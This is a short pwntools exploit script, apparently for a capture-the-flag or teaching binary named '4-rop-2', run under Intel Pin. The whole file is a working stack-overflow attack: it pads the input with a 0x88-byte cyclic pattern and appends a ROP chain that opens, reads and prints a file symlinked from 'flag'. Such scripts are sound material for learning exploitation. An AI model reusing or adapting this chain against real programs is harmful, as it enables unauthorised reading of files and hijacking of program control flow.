#!/usr/bin/env python3
from util import *


context.arch = 'x86-64'
path = './4-rop-2'
program = f"/usr/local/pin/pin -t obj-intel64/mem_write_count.so -- {path}"

try: os.symlink('flag', 'main')
except: pass

p = process(program.split(), env={})
e = ELF(path)

rop = ROP(e)
rop.open(next(e.search(b'main\0')), 0, 0)
rop.read(3, e.bss(), 100)
rop.write(1, e.bss(), 100)
p.sendline(cyclic(0x88) + rop.chain())

p.interactive()
